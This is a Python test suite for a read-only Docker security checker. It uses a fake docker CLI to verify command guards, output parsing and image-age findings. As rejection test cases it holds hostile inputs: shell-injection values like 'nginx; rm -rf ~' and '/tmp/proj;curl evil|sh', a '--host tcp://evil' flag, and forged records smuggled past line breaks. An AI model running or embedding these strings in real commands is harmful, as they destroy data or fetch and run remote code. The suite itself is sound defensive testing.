"""The Docker posture check: read-only facts, the command guard, findings, and the opt-in Docker Hub lookup.

Nothing here runs Docker. FakeDocker answers the docker CLI from a small
in-memory daemon and renders only the template fields a format names, the
way the real CLI does. Every container in it carries a planted key in its
environment, command line, mounts and labels: if OmaKeel ever asked for one
of them, it would show up in the document and the tests would fail.
"""

import dataclasses
import datetime
import json
import os
import re
import subprocess
import sys
import unittest

import support  # noqa: F401  (sets the import path)
from omakeel import cli, collect, docker, dockerhub, model, parse, snooze, web
from test_intel import DAY, NOW, HarnessCase

# Fake keys in the shape of real ones, built in pieces like tests/test_agents.py.
SECRET = "sk-ant-api03-" + "FAKE" * 8
SECRETS = (SECRET, "hunter2-" + "planted", "ghp_" + "FAKE" * 9)
FORBIDDEN_FIELDS = ("Env", "Cmd", "Args", "Path", "Mounts", "Entrypoint", "HostConfig", "{{json .}}", "{{.}}")


def go_json(value):
    """JSON as Docker's Go encoder writes it: non-ASCII raw (U+0085 included), U+2028 and U+2029 escaped."""
    return json.dumps(value, ensure_ascii=False).replace("\u2028", "\\u2028").replace("\u2029", "\\u2029")


def image_id(n):
    return "sha256:" + f"{n:02x}" * 32


def container_id(n):
    return f"{n:02x}" * 32


def stamp(seconds):
    return datetime.datetime.fromtimestamp(seconds, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S.123456789Z")


class FakeDocker:
    """A docker CLI that only reads, answering from images and containers set by the test."""

    def __init__(self):
        self.images = {}
        self.containers = []
        self.calls = []
        self.fail = None            # (code, stderr) for every call, or an exception to raise
        self.fail_on = None         # only calls whose argv contains this word fail

    def image(self, n, tags=(), age_days=10, size=100 * 1024 ** 2, digests=None, created=None):
        self.images[image_id(n)] = {
            "created": created if created is not None else stamp(NOW - age_days * DAY),
            "size": size, "tags": list(tags),
            "digests": list(digests if digests is not None else [f"{t.split(':')[0]}@{image_id(n)}" for t in tags]),
        }
        return image_id(n)

    def container(self, n, name, image, reference, running=True, project="", folder=""):
        labels = {"API_TOKEN": SECRETS[2], "com.example.password": SECRETS[1]}
        if project:
            labels["com.docker.compose.project"] = project
            labels["com.docker.compose.project.working_dir"] = folder
        self.containers.append({
            "id": container_id(n), "name": name, "image": image, "reference": reference, "running": running,
            "labels": labels, "env": [f"ANTHROPIC_API_KEY={SECRET}"], "cmd": ["--password", SECRETS[1]],
        })

    def _container_field(self, c, action):
        """One template action, rendered as Docker does: raw text, or JSON for `json X`."""
        encoded = action.startswith("json ")
        inner = action[len("json "):].strip("() ") if encoded else action
        label = re.fullmatch(r'index \.Config\.Labels "([^"]+)"', inner)
        if label:
            value = c["labels"].get(label.group(1))
            if value is None:
                return "null" if encoded else "<no value>"
        else:
            fields = {".Id": c["id"], ".Name": "/" + c["name"], ".Image": c["image"], ".Config.Image": c["reference"],
                      ".State.Running": c["running"]}
            if inner not in fields:
                # Anything else (environment, command line, mounts, every label) is where secrets live.
                return " ".join(SECRETS) + json.dumps(c)
            value = fields[inner]
        if encoded:
            return go_json(value)
        return ("true" if value else "false") if isinstance(value, bool) else str(value)

    def _image_field(self, image_key, action):
        image = self.images[image_key]
        fields = {".Id": image_key, ".Created": image["created"], ".Size": str(image["size"]),
                  "json .RepoTags": json.dumps(image["tags"]), "json .RepoDigests": json.dumps(image["digests"])}
        return fields.get(action, " ".join(SECRETS))

    def _render(self, fmt, field):
        return re.sub(r"\{\{(.*?)\}\}", lambda m: field(m.group(1).strip()), fmt)

    def __call__(self, argv):
        self.calls.append(list(argv))
        if self.fail is not None and (self.fail_on is None or self.fail_on in argv):
            if isinstance(self.fail, BaseException) or isinstance(self.fail, type):
                raise self.fail if isinstance(self.fail, BaseException) else self.fail(argv[0])
            return self.fail
        words = argv[1:]
        if words[:2] == ["container", "ls"]:
            listed = [c for c in self.containers if c["running"] or "--all" in words]
            return 0, "".join(c["id"] + "\n" for c in listed), ""
        if words[:2] == ["image", "ls"]:
            dangling = "dangling=true" in words
            return 0, "".join(i + "\n" for i, image in self.images.items() if (not image["tags"]) == dangling), ""
        if words[:2] in (["container", "inspect"], ["image", "inspect"]):
            fmt, ids = words[3], words[4:]
            out, missing = [], False
            for wanted in ids:
                if words[0] == "container":
                    found = next((c for c in self.containers if c["id"] == wanted), None)
                    if found:
                        out.append(self._render(fmt, lambda a, c=found: self._container_field(c, a)))
                    else:
                        missing = True
                elif wanted in self.images:
                    out.append(self._render(fmt, lambda a, i=wanted: self._image_field(i, a)))
                else:
                    missing = True
            text = "".join(line + "\n" for line in out)
            return (1, text, "Error: No such object") if missing else (0, text, "")
        return 1, "", "unknown command"


class DockerCase(HarnessCase):
    """A harness whose docker CLI is FakeDocker, and whose Docker Hub answers from self.hub."""

    def setUp(self):
        super().setUp()
        self.docker = FakeDocker()
        self.machine.routes["docker container"] = self.docker
        self.machine.routes["docker image"] = self.docker
        self.machine.routes["docker ps"] = (0, "", "")
        self.hub = {}
        self.hub_calls = []
        machine, hub, hub_calls = self.machine, self.hub, self.hub_calls
        plain = machine.deps

        def deps():
            def request(url, body=None):
                hub_calls.append(url)
                outcome = hub.get(url, OSError("offline"))
                if isinstance(outcome, BaseException):
                    raise outcome
                return outcome
            return dataclasses.replace(plain(), hub=request)

        machine.deps = deps

    def scan(self, now=NOW):
        code, out, err = self.machine.invoke("scan", now=now)
        self.assertEqual(code, 0, err)
        return self.machine.document()

    def docker_findings(self, doc=None):
        doc = doc or self.machine.document()
        return {f["id"]: f for f in doc["findings"] if f["category"] == "docker"}

    def stored_snoozes(self):
        with open(self.machine.path("snoozes.json"), encoding="utf-8") as handle:
            return snooze.parse_store(json.load(handle))

    def docker_commands(self):
        return [argv for argv in self.machine.runs.calls if argv[0] == "docker"]

    def web_container(self, age_days=200, newer=False, **extra):
        old = self.docker.image(1, [] if newer else ["nginx:latest"], age_days=age_days)
        if newer:
            self.docker.image(2, ["nginx:latest"], age_days=2)
        self.docker.container(1, "web", old, "nginx", **extra)
        return old


# ---- parsers


class ParserTests(unittest.TestCase):
    def test_ids_come_back_in_order_once_each_and_anything_else_is_refused(self):
        a, b = container_id(1), image_id(2)
        self.assertEqual(parse.parse_docker_ids(f"{a}\n{b}\n\n{a}\n"), [a, b])
        self.assertEqual(parse.parse_docker_ids(""), [])
        for garbage in ("Error: something", "abc123", a + " extra", "<none>"):
            with self.assertRaises(parse.ParseError, msg=garbage):
                parse.parse_docker_ids(garbage)

    def line(self, *fields):
        return "\t".join(fields) + "\n"

    def cline(self, *fields):
        """A container line as docker.CONTAINER_FORMAT prints it: one JSON array, running as a JSON boolean."""
        values = [{"true": True, "false": False}.get(f, f) if i == 4 else f for i, f in enumerate(fields)]
        return go_json(values) + "\n"

    def test_a_container_line_keeps_only_docker_shaped_values(self):
        text = self.cline(container_id(1), "/web", image_id(1), "nginx:1.27", "true", "site", "/home/a/site")
        text += self.cline(container_id(2), "/db", image_id(2), "postgres", "false", None, None)
        first, second = parse.parse_docker_containers(text)
        self.assertEqual(first, {"id": container_id(1), "name": "web", "imageId": image_id(1), "reference": "nginx:1.27",
                                 "running": True, "project": "site", "folder": "/home/a/site"})
        self.assertEqual((second["running"], second["project"], second["folder"]), (False, None, None))

    def test_an_odd_reference_or_project_is_dropped_and_an_odd_name_or_shape_is_refused(self):
        odd = self.cline(container_id(1), "/web", image_id(1), "nginx; rm -rf ~", "true", "My Project!", "relative/dir")
        container = parse.parse_docker_containers(odd)[0]
        self.assertEqual((container["reference"], container["project"], container["folder"]), (None, None, None))
        for bad in (
            self.cline(container_id(1), "/bad name", image_id(1), "nginx", "true", "", ""),
            self.cline(container_id(1), "/web", "not-an-id", "nginx", "true", "", ""),
            self.cline(container_id(1), "/web", image_id(1), "nginx", "maybe", "", ""),
            self.cline(container_id(1), "/web", image_id(1), "nginx"),
            "garbage\n",
        ):
            with self.assertRaises(parse.ParseError, msg=bad):
                parse.parse_docker_containers(bad)

    def test_one_unreadable_line_leaves_only_that_container_out(self):
        good = self.cline(container_id(1), "/web", image_id(1), "nginx", "true", "a\tb", "/tmp/x\ny")
        bad = self.cline(container_id(2), "/bad name", image_id(1), "nginx", "true", None, None)
        found = parse.parse_docker_containers(bad + "not json\n" + good + "[1, 2]\n")
        self.assertEqual([(c["name"], c["project"], c["folder"]) for c in found], [("web", None, None)])
        images = parse.parse_docker_images("garbage\n" + self.line(image_id(1), "2024-01-03T04:05:06Z", "1", "[]", "[]"))
        self.assertEqual(list(images), [image_id(1)])

    def test_unicode_line_breaks_in_labels_never_split_or_forge_a_container(self):
        # Docker's json escapes \n, but not U+0085, and str.splitlines() breaks on it and other separators.
        forged = '["' + container_id(77) + '","/evil","' + image_id(1) + '","evil:latest",true,"'
        for sep in ("\x85", "\u2028", "\u2029", "\x1c", "\x1d", "\x1e", "\x0b", "\x0c"):
            with self.subTest(hex(ord(sep))):
                text = self.cline(container_id(1), "/web", image_id(1), "nginx", "true", "x" + sep + forged, "/tmp/ok")
                found = parse.parse_docker_containers(text)
                self.assertEqual([(c["name"], c["project"]) for c in found], [("web", None)])

    def test_records_end_only_at_a_newline_and_a_trailing_carriage_return_is_fine(self):
        crlf = self.cline(container_id(1), "/web", image_id(1), "nginx", "true", None, None).replace("\n", "\r\n")
        self.assertEqual([c["name"] for c in parse.parse_docker_containers(crlf)], ["web"])
        self.assertEqual(parse.parse_docker_ids(container_id(1) + "\r\n" + container_id(2) + "\r\n"),
                         [container_id(1), container_id(2)])
        self.assertEqual(len(parse.parse_docker_ps("web\t0.0.0.0:8080->80/tcp\r\n")), 1)
        # An image's tag list comes from Docker's json too, which writes U+0085 raw.
        forged = self.line(image_id(9), "2024-01-01T00:00:00Z", "1", "[]", "[]").rstrip("\n")
        tags = go_json(["nginx:latest", "x\x85" + forged])
        line = self.line(image_id(1), "2024-01-03T04:05:06Z", "1", tags, "[]").replace("\n", "\r\n")
        images = parse.parse_docker_images(line)
        self.assertEqual(list(images), [image_id(1)])
        self.assertEqual(images[image_id(1)]["tags"], ["nginx:latest"])

    def test_a_compose_folder_with_shell_characters_is_dropped(self):
        # The folder is shown and copied for a terminal, so nothing a shell would act on may pass.
        hostile = ["/tmp/$(id)", "/tmp/proj;curl evil|sh", "/tmp/`id`", "/tmp/a&b", "/tmp/a>b", "/tmp/a<b",
                   "/tmp/{a,b}", "/tmp/a*", "/tmp/a?", "/tmp/a!b", "/tmp/'q'", '/tmp/"q"', "/tmp/a\\b", "/tmp/a(b)",
                   "/tmp/a\x1bb", "/tmp/a#b"]
        for folder in hostile:
            with self.subTest(folder):
                line = self.cline(container_id(1), "/web", image_id(1), "nginx", "true", "site", folder)
                self.assertIsNone(parse.parse_docker_containers(line)[0]["folder"])
        for folder in ("/home/alice/my site", "/srv/app-1/compose_v2", "/home/alice/Café"):
            line = self.cline(container_id(1), "/web", image_id(1), "nginx", "true", "site", folder)
            self.assertEqual(parse.parse_docker_containers(line)[0]["folder"], folder)

    def test_image_lines_give_the_build_time_size_and_docker_shaped_tags(self):
        text = self.line(image_id(1), "2024-01-03T04:05:06.123456789Z", "1234", '["nginx:latest","<none>:<none>"]',
                         '["nginx@' + image_id(1) + '"]')
        text += self.line(image_id(2), "0001-01-01T00:00:00Z", "5", "null", "[]")
        images = parse.parse_docker_images(text)
        self.assertEqual(images[image_id(1)], {"created": 1704254706, "size": 1234, "tags": ["nginx:latest"],
                                               "digests": ["nginx@" + image_id(1)]})
        self.assertEqual(images[image_id(2)]["tags"], [])
        for bad in (self.line(image_id(1), "x", "big", "[]", "[]"), self.line(image_id(1), "x", "1", "{nope", "[]"),
                    self.line(image_id(1), "x", "1", '"text"', "[]"), "garbage\n"):
            with self.assertRaises(parse.ParseError, msg=bad):
                parse.parse_docker_images(bad)

    def test_tag_lists_nested_too_deeply_are_unreadable_not_a_crash(self):
        deep = "[" * 300_000 + "]" * 300_000
        with self.assertRaises(parse.ParseError):
            parse.parse_docker_images(self.line(image_id(1), "2024-01-03T04:05:06Z", "1", deep, "[]"))

    def test_docker_times_read_utc_and_offsets_and_refuse_anything_else(self):
        self.assertEqual(parse.docker_time("2024-01-01T00:00:00Z"), 1704067200)
        self.assertEqual(parse.docker_time("2024-01-01T02:00:00+02:00"), 1704067200)
        self.assertEqual(parse.docker_time("1970-01-01T00:00:00Z"), 0)
        for bad in ("", "yesterday", "2024-13-01T00:00:00Z", "2024-01-01 00:00:00"):
            self.assertIsNone(parse.docker_time(bad), bad)

    def test_references_resolve_the_way_docker_reads_them(self):
        same = [docker.split_reference(r) for r in ("nginx", "nginx:latest", "docker.io/library/nginx:latest",
                                                    "index.docker.io/library/nginx")]
        self.assertTrue(all(s == {"registry": "docker.io", "path": "library/nginx", "repo": "docker.io/library/nginx",
                                  "tag": "latest", "digest": None} for s in same))
        self.assertEqual(docker.split_reference("ghcr.io/owner/app:2"),
                         {"registry": "ghcr.io", "path": "owner/app", "repo": "ghcr.io/owner/app", "tag": "2", "digest": None})
        self.assertEqual(docker.split_reference("localhost:5000/app")["repo"], "localhost:5000/app")
        pinned = docker.split_reference("redis@" + image_id(3))
        self.assertEqual((pinned["tag"], pinned["digest"]), (None, image_id(3)))
        for not_a_name in (None, "", image_id(1), "0123456789ab"):
            self.assertIsNone(docker.split_reference(not_a_name))
        self.assertEqual(docker.hub_key(docker.split_reference("nginx")), "library/nginx:latest")
        self.assertEqual(docker.hub_key(docker.split_reference("grafana/grafana:11")), "grafana/grafana:11")
        for elsewhere in ("ghcr.io/owner/app:2", "redis@" + image_id(3), "a/b/c:1", "evil.example/docker.io/x:1",
                          "docker.io.evil.example/team/app:1"):
            self.assertIsNone(docker.hub_key(docker.split_reference(elsewhere)), elsewhere)


# ---- the read-only guard


class GuardTests(unittest.TestCase):
    ID = container_id(1)

    def test_every_command_omakeel_runs_passes_the_guard(self):
        allowed = [
            ("ps", "--format", docker.PORTS_FORMAT),
            ("container", "ls", "--all", "--quiet", "--no-trunc"),
            ("container", "inspect", "--format", docker.CONTAINER_FORMAT, self.ID),
            ("image", "ls", "--quiet", "--no-trunc", "--filter", "dangling=true"),
            ("image", "inspect", "--format", docker.IMAGE_FORMAT, image_id(1), image_id(2)),
        ]
        for words in allowed:
            self.assertEqual(docker.command(*words), ["docker", *words])

    def test_every_command_that_changes_anything_is_refused(self):
        changing = [
            ("pull", "nginx"), ("push", "nginx"), ("run", "nginx"), ("exec", self.ID, "sh"), ("start", self.ID),
            ("stop", self.ID), ("restart", self.ID), ("kill", self.ID), ("rm", self.ID), ("rmi", image_id(1)),
            ("build", "."), ("login",), ("logout",), ("tag", "a", "b"), ("commit", self.ID), ("cp", "a", "b"),
            ("create", "nginx"), ("update", self.ID), ("rename", "a", "b"), ("pause", self.ID), ("load",), ("save", "x"),
            ("image", "prune"), ("image", "rm", image_id(1)), ("image", "pull", "nginx"), ("image", "tag", "a", "b"),
            ("image", "push", "x"), ("image", "build", "."), ("container", "prune"), ("container", "rm", self.ID),
            ("container", "stop", self.ID), ("container", "kill", self.ID), ("container", "exec", self.ID, "sh"),
            ("container", "run", "x"), ("container", "start", self.ID), ("container", "restart", self.ID),
            ("container", "update", self.ID), ("system", "prune"), ("system", "df"), ("volume", "rm", "x"),
            ("volume", "prune"), ("network", "prune"), ("builder", "prune"), ("compose", "up"), ("compose", "down"),
            ("context", "use", "x"), ("plugin", "install", "x"), ("swarm", "init"), ("info",), ("version",),
            (), ("container",), ("image",), ("ps", "-a"),
        ]
        for words in changing:
            with self.assertRaises(docker.Refused, msg=words):
                docker.command(*words)

    def test_global_flags_other_formats_filters_and_odd_arguments_are_refused(self):
        refused = [
            ("--host", "tcp://evil", "ps"), ("-H", "x", "container", "ls"),
            ("container", "ls", "--host", "tcp://evil"), ("container", "ls", "--context", "x"),
            ("container", "ls", "--format", docker.CONTAINER_FORMAT), ("container", "ls", "--filter", "dangling=true"),
            ("container", "inspect", "--format", "{{json .Config.Env}}", self.ID),
            ("container", "inspect", "--format", "{{json .}}", self.ID),
            ("container", "inspect", self.ID),  # no format: Docker would print everything, env included
            ("container", "inspect", "--format", docker.CONTAINER_FORMAT, "web; rm -rf ~"),
            ("container", "inspect", "--format", docker.CONTAINER_FORMAT, "--size", self.ID),
            ("container", "inspect", "--format"),
            ("image", "ls", "--filter", "label=x"), ("image", "ls", "--filter"), ("image", "ls", "--all"),
            ("image", "inspect", "--format", docker.CONTAINER_FORMAT, image_id(1)),
            ("ps", "--format", "{{.Command}}"), ("ps", "--no-trunc", "--format", docker.PORTS_FORMAT),
            ("container", "ls", 7), ("container", "ls", None),
        ]
        for words in refused:
            with self.assertRaises(docker.Refused, msg=words):
                docker.command(*words)

    def test_no_format_names_a_field_that_can_hold_a_secret(self):
        # HOST_FORMAT is the deep scan's, checked field by field in tests/test_dockerscan.py.
        for fmt in (f for formats in docker.FORMATS.values() for f in formats if f != docker.HOST_FORMAT):
            for field in FORBIDDEN_FIELDS:
                self.assertNotIn(field, fmt)
            for label in re.findall(r'index \.Config\.Labels "([^"]+)"', fmt):
                self.assertTrue(label.startswith("com.docker.compose.project"), label)
            self.assertNotIn(".Config.Labels}}", fmt)

    def test_a_refused_command_never_reaches_the_runner(self):
        ran = []
        with self.assertRaises(docker.Refused):
            docker.run_read_only(lambda argv, timeout: ran.append(argv), "image", "prune")
        self.assertEqual(ran, [])


# ---- states: not installed, stopped, denied, failed


class StateTests(DockerCase):
    def test_docker_not_installed_is_silent_and_runs_nothing_else(self):
        self.docker.fail = FileNotFoundError
        doc = self.scan()
        self.assertEqual(self.docker_findings(doc), {})
        self.assertEqual(len(self.docker.calls), 1)
        self.assertFalse(any(f["id"].startswith(("docker", "tool:docker")) for f in doc["findings"]))

    def test_a_stopped_daemon_is_silent(self):
        self.docker.fail = (1, "", "Cannot connect to the Docker daemon at unix:///var/run/docker.sock. "
                                   "Is the docker daemon running?\n")
        self.assertEqual(self.docker_findings(self.scan()), {})

    def test_permission_denied_is_one_quiet_notice_that_cannot_be_dismissed(self):
        self.docker.fail = (1, "", "permission denied while trying to connect to the Docker daemon socket at "
                                   "unix:///var/run/docker.sock: Get \"http://%2Fvar%2Frun%2Fdocker.sock/v1.47/containers/json\"\n")
        doc = self.scan()
        found = self.docker_findings(doc)
        self.assertEqual(list(found), [docker.TOOL_ID])
        notice = found[docker.TOOL_ID]
        self.assertEqual((notice["kind"], notice["level"]), ("tool-docker-denied", "quiet"))
        self.assertEqual((notice["canDismiss"], notice["dismissBlock"]), (False, "coverage"))
        self.assertFalse(doc["summary"]["barVisible"])
        self.assertNotIn("docker.sock", json.dumps(notice))
        code, _, _ = self.machine.invoke("dismiss", docker.TOOL_ID)
        self.assertEqual(code, cli.EXIT_REFUSED)

    def test_a_timeout_garbage_or_too_much_output_is_one_quiet_failed_notice(self):
        outcomes = {
            "timed-out": subprocess.TimeoutExpired(["docker"], 8),
            "unreadable": (0, "this is not docker output\n", ""),
            "too-much-output": (0, "a" * (docker.MAX_OUTPUT + 1), ""),
            "error": (125, "", "Error response from daemon: something broke at tcp://user:pw@host\n"),
        }
        for reason, outcome in outcomes.items():
            with self.subTest(reason):
                self.docker.fail = outcome
                found = self.docker_findings(self.scan())
                self.assertEqual(list(found), [docker.TOOL_ID])
                self.assertEqual(found[docker.TOOL_ID]["kind"], "tool-docker-failed")
                self.assertEqual(found[docker.TOOL_ID]["params"], {"reason": reason})
                self.assertEqual(found[docker.TOOL_ID]["level"], "quiet")
                self.assertNotIn("user:pw", json.dumps(found))

    def test_a_failure_on_a_later_command_still_gives_only_the_notice(self):
        self.web_container(age_days=400)
        self.docker.fail, self.docker.fail_on = (0, "garbage\n", ""), "inspect"
        self.assertEqual(list(self.docker_findings(self.scan())), [docker.TOOL_ID])

    def test_no_containers_and_no_images_is_silent(self):
        self.assertEqual(self.docker_findings(self.scan()), {})

    def test_a_container_gone_between_listing_and_inspect_is_skipped_and_proves_nothing(self):
        self.web_container(age_days=400)
        ghost = dict(self.docker.containers[0], id=container_id(9), name="ghost")

        def vanish(argv):
            if argv[1:3] == ["container", "ls"] and ghost not in self.docker.containers:
                self.docker.containers.append(ghost)
            elif argv[1:3] == ["container", "inspect"]:
                self.docker.containers.remove(ghost)
            return self.docker(argv)
        self.machine.routes["docker container"] = vanish
        facts = docker.gather(self.docker_run(), NOW)
        self.assertEqual([c["name"] for c in facts["containers"]], ["web"])
        self.assertFalse(facts["complete"])
        self.assertNotIn(docker.IMAGE_PREFIX, model.settled({**support.facts(config=model.DEFAULT_CONFIG), "docker_posture": facts}))
        self.assertEqual(list(self.docker_findings(self.scan())), ["docker:image:web"])

    def docker_run(self):
        return lambda argv, timeout: self.machine.routes["docker container" if argv[1] == "container" else "docker image"](argv)

    def test_many_containers_are_capped_and_the_listing_proves_nothing(self):
        image = self.docker.image(1, ["nginx:latest"], age_days=400)
        for n in range(docker.MAX_CONTAINERS + 5):
            self.docker.containers.append({"id": f"{n:064x}", "name": f"c{n}", "image": image, "reference": "nginx",
                                           "running": True, "labels": {}, "env": [], "cmd": []})
        facts = docker.gather(self.docker_run(), NOW)
        self.assertEqual(len(facts["containers"]), docker.MAX_CONTAINERS)
        self.assertFalse(facts["complete"])
        self.assertNotIn(docker.IMAGE_PREFIX, docker.settled_prefixes(facts, False))

    def test_stopped_containers_never_crowd_a_running_one_out_of_the_cap(self):
        image = self.docker.image(1, ["nginx:latest"], age_days=400)
        for n in range(docker.MAX_CONTAINERS + 5):
            self.docker.containers.append({"id": f"{n:064x}", "name": f"stopped{n}", "image": image, "reference": "nginx",
                                           "running": False, "labels": {}, "env": [], "cmd": []})
        self.docker.container(250, "web", image, "nginx")
        facts = docker.gather(self.docker_run(), NOW)
        self.assertEqual([c["name"] for c in facts["containers"]], ["web"])
        self.assertIn("docker:image:web", self.docker_findings(self.scan()))

    def test_every_docker_command_of_a_scan_is_read_only_and_never_through_a_shell(self):
        self.web_container(age_days=400, project="site", folder=self.machine.home)
        self.docker.image(5, [], size=3 * 1024 ** 3)
        self.scan()
        commands = self.docker_commands()
        self.assertGreaterEqual(len(commands), 6)
        for argv in commands:
            self.assertIsInstance(argv, list)
            self.assertEqual(docker.command(*argv[1:]), argv)
        self.assertEqual({tuple(a[1:3]) if a[1] != "ps" else ("ps",) for a in commands},
                         {("ps",), ("container", "ls"), ("container", "inspect"), ("image", "ls"), ("image", "inspect")})


# ---- findings and scoring


class FindingTests(DockerCase):
    def test_a_copy_over_six_months_old_is_quiet_and_over_a_year_is_a_warning(self):
        for age, level in ((179, None), (180, "quiet"), (364, "quiet"), (365, "warning"), (1200, "warning")):
            with self.subTest(age):
                self.docker = FakeDocker()
                self.machine.routes["docker container"] = self.machine.routes["docker image"] = self.docker
                self.web_container(age_days=age)
                found = self.docker_findings(self.scan())
                if level is None:
                    self.assertEqual(found, {})
                    continue
                finding = found["docker:image:web"]
                self.assertEqual((finding["kind"], finding["level"], finding["reach"]), ("docker-image-old", level, "container"))
                self.assertEqual(finding["fix"], "docker pull nginx")
                self.assertEqual(finding["params"]["built"], stamp(NOW - age * DAY)[:10])

    def test_only_a_very_old_image_lights_the_bar(self):
        self.web_container(age_days=200)
        self.assertFalse(self.scan()["summary"]["barVisible"])
        self.docker.images[image_id(1)]["created"] = stamp(NOW - 400 * DAY)
        doc = self.scan()
        self.assertTrue(doc["summary"]["barVisible"])
        self.assertEqual(doc["summary"]["warning"], 1)

    def test_a_placeholder_or_future_build_date_is_never_called_old(self):
        for created in ("1970-01-01T00:00:00Z", "0001-01-01T00:00:00Z", stamp(NOW + 30 * DAY), "not a date"):
            with self.subTest(created):
                self.docker = FakeDocker()
                self.machine.routes["docker container"] = self.machine.routes["docker image"] = self.docker
                old = self.docker.image(1, ["nginx:latest"], created=created)
                self.docker.container(1, "web", old, "nginx")
                self.assertEqual(self.docker_findings(self.scan()), {})

    def test_a_newer_copy_already_downloaded_says_the_container_still_runs_the_old_one(self):
        self.web_container(age_days=20, newer=True)
        finding = self.docker_findings(self.scan())["docker:image:web"]
        self.assertEqual((finding["kind"], finding["level"]), ("docker-image-replaced", "quiet"))
        self.assertIsNone(finding["fix"])
        self.assertEqual(finding["params"]["newer"], image_id(2).split(":")[1][:12])
        self.assertIn("already downloaded", finding["evidence"]["proof"])

    def test_a_tag_moved_to_an_older_image_is_never_called_a_newer_copy(self):
        # nginx:latest now points at an image built 800 days ago; the container runs one built 10 days ago.
        running = self.docker.image(1, [], age_days=10)
        self.docker.image(2, ["nginx:latest"], age_days=800)
        self.docker.container(1, "web", running, "nginx", project="site", folder=self.machine.home)
        self.assertEqual(self.docker_findings(self.scan()), {}, "a 10-day-old copy is not old, and the tag is not newer")

    def test_an_old_image_whose_tag_moved_to_an_older_one_says_so_and_offers_no_command(self):
        running = self.docker.image(1, [], age_days=400)
        self.docker.image(2, ["nginx:latest"], age_days=800)
        self.docker.container(1, "web", running, "nginx", project="site", folder=self.machine.home)
        finding = self.docker_findings(self.scan())["docker:image:web"]
        self.assertEqual(finding["kind"], "docker-image-old")
        self.assertEqual(finding["params"]["newer"], "")
        self.assertIsNone(finding["fix"], "restarting or pulling could switch it to the other, older image")
        self.assertIn("now points at a different image", finding["evidence"]["proof"])
        self.assertIn("not a newer one", finding["evidence"]["proof"])
        self.assertIs(finding["params"]["moved"], True, "the board needs to know, so it never says to recreate it as before")

    def test_a_moved_name_with_a_newer_copy_on_docker_hub_is_marked_moved_too(self):
        self.set_switches("docker_updates")
        running = self.docker.image(1, [], age_days=20, digests=["nginx@" + image_id(1)])
        self.docker.image(2, ["nginx:latest"], age_days=800)
        self.docker.container(1, "web", running, "nginx")
        self.hub[HubTests.URL] = hub_page(image_id(9))
        finding = self.docker_findings(self.scan())["docker:update:web"]
        self.assertEqual((finding["params"]["moved"], finding["fix"]), (True, None))

    def test_an_image_whose_name_did_not_move_is_not_marked_moved(self):
        self.web_container(age_days=400)
        self.assertIs(self.docker_findings(self.scan())["docker:image:web"]["params"]["moved"], False)

    def test_the_image_id_survives_a_long_container_name_and_image_name(self):
        # The moved-image fix points at this id under Proof & location, and proof lines are cut at 240 characters.
        name = "c" * 128
        reference = "registry.example.com/" + "/".join(["team" + "x" * 40] * 4) + ":" + "t" * 40
        running = self.docker.image(1, [], age_days=400)
        self.docker.image(2, [reference], age_days=800)
        self.docker.container(1, name, running, reference)
        finding = self.docker_findings(self.scan())["docker:image:" + name]
        self.assertTrue(finding["params"]["moved"])
        first = finding["evidence"]["proof"].split("\n")[0]
        self.assertGreater(len(f"{name} {reference}"), model.MAX_PROOF_LINE_CHARS)
        self.assertIn(image_id(1)[7:19], first)

    def test_tabs_and_newlines_in_compose_labels_never_hide_or_invent_containers(self):
        # A label can come from an image's own config, so a hostile image controls these bytes.
        old = self.docker.image(1, ["nginx:latest"], age_days=1200)
        self.docker.container(1, "web", old, "nginx")
        forged = "\t".join([container_id(77), "/evil", old, "evil:latest", "true", "", ""])
        for n, (project, folder) in enumerate((("a\tb", "/tmp/ok"), ("site", "/tmp/ok\n" + forged),
                                              ("x\ny", "/tmp/a\tb"))):
            for running in (False, True):
                self.docker.container(10 + 2 * n + running, f"odd{n}{'r' if running else 's'}", old, "nginx",
                                      running=running, project=project, folder=folder)
        found = self.docker_findings(self.scan())
        self.assertNotIn(docker.TOOL_ID, found, "one odd container must not fail the whole check")
        self.assertEqual(found["docker:image:web"]["level"], "warning")
        self.assertFalse(any("evil" in key for key in found), list(found))
        self.assertFalse(any("evil" in (f["fix"] or "") for f in found.values()))
        running = {key for key in found if key.startswith(docker.IMAGE_PREFIX)}
        self.assertEqual(running, {"docker:image:web", "docker:image:odd0r", "docker:image:odd1r", "docker:image:odd2r"})
        for key in ("docker:image:odd0r", "docker:image:odd2r"):
            self.assertIs(found[key]["params"]["compose"], False, "a project label with a tab or newline is dropped")
        self.assertEqual(found["docker:image:odd1r"]["fix"], "docker compose -p site pull && docker compose -p site up -d",
                         "a valid project keeps its command; only the folder with a newline in it is dropped")
        for key in running - {"docker:image:web"}:
            self.assertEqual(found[key]["evidence"]["paths"], [], "no folder with a tab or newline is ever shown")

    def test_a_unicode_line_break_in_a_label_never_forges_a_container_in_a_scan(self):
        old = self.docker.image(1, ["nginx:latest"], age_days=1200)
        self.docker.container(1, "web", old, "nginx")
        forged = '["' + container_id(77) + '","/evil","' + old + '","evil:latest",true,"'
        self.docker.container(2, "odd", old, "nginx", project="x\x85" + forged, folder="/tmp/ok")
        found = self.docker_findings(self.scan())
        self.assertEqual(set(found), {"docker:image:web", "docker:image:odd"})
        self.assertEqual(found["docker:image:web"]["level"], "warning")

    def test_unicode_line_breaks_in_both_labels_keep_every_container_and_forge_none(self):
        old = self.docker.image(1, ["nginx:latest"], age_days=1200)
        self.docker.container(1, "web", old, "nginx")
        forged = '["' + container_id(77) + '","/evil","' + old + '","evil:latest",true,"'
        for n, sep in enumerate(("\x85", "\u2028", "\u2029", "\x0b", "\x0c", "\x1c")):
            self.docker.container(10 + n, f"odd{n}", old, "nginx", project="x" + sep + forged, folder="/tmp/a" + sep + forged)
        found = self.docker_findings(self.scan())
        self.assertNotIn(docker.TOOL_ID, found)
        self.assertEqual(set(found), {"docker:image:web"} | {f"docker:image:odd{n}" for n in range(6)})
        self.assertEqual(found["docker:image:web"]["level"], "warning")
        for n in range(6):
            odd = found[f"docker:image:odd{n}"]
            self.assertEqual((odd["params"]["compose"], odd["evidence"]["paths"], odd["fix"]), (False, [], "docker pull nginx"))

    def test_the_only_container_with_a_unicode_line_break_is_still_checked(self):
        old = self.docker.image(1, ["nginx:latest"], age_days=1200)
        self.docker.container(1, "only", old, "nginx", project="x\x85y", folder="/tmp/a\x85b")
        found = self.docker_findings(self.scan())
        self.assertEqual(list(found), ["docker:image:only"])
        self.assertEqual(found["docker:image:only"]["level"], "warning")

    def test_a_tag_moved_to_an_image_with_no_usable_date_is_not_called_newer(self):
